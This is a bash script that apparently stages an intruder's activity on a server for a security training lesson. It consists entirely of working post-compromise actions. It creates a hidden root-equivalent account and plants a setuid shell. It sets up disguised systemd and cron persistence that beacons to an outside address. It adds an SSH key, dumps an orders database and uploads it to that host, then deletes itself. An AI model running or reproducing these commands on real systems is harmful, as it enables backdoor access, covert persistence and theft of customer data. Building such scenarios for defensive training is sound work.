#!/bin/bash
# the staged attacker's actions on press01 (lesson 13.4), run once as root through designer1's sudo; deletes itself at the end
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysupd
echo "sysupd:$(head -c 12 /dev/urandom | base64)" | chpasswd
cp /bin/bash /var/tmp/.x; chmod 4755 /var/tmp/.x
DEBIAN_FRONTEND=noninteractive apt-get install -y socat > /dev/null 2>&1
mkdir -p /tmp/.cache; cp /usr/bin/bash /tmp/.cache/kworker
printf 'n=0\nwhile true; do n=$((n+1)); curl -s -m 3 -d "n=$n" http://198.51.100.7:8082/ > /dev/null 2>&1; sleep 20; done\n' > /tmp/.cache/.k
printf '[Unit]\nDescription=D-Bus update helper\n\n[Service]\nExecStart=/tmp/.cache/kworker /tmp/.cache/.k\nRestart=always\n\n[Install]\nWantedBy=multi-user.target\n' > /etc/systemd/system/dbus-update.service
systemctl daemon-reload; systemctl enable --now dbus-update.service > /dev/null 2>&1
(crontab -l 2>/dev/null; echo '*/10 * * * * /tmp/.cache/kworker /tmp/.cache/.k > /dev/null 2>&1') | crontab -
ssh-keygen -q -t ed25519 -N '' -C 'ops@vps' -f /tmp/.k1; mkdir -p /home/designer1/.ssh; cat /tmp/.k1.pub >> /home/designer1/.ssh/authorized_keys
chown -R designer1: /home/designer1/.ssh; chmod 700 /home/designer1/.ssh; chmod 600 /home/designer1/.ssh/authorized_keys; rm -f /tmp/.k1 /tmp/.k1.pub
sqlite3 /srv/orders/orders.db .dump | gzip > /tmp/o.sql.gz
curl -s -m 5 -T /tmp/o.sql.gz http://198.51.100.7:8082/o.sql.gz > /dev/null 2>&1
rm -f /tmp/o.sql.gz /tmp/.cache/kworker /tmp/.cache/.k "$0"
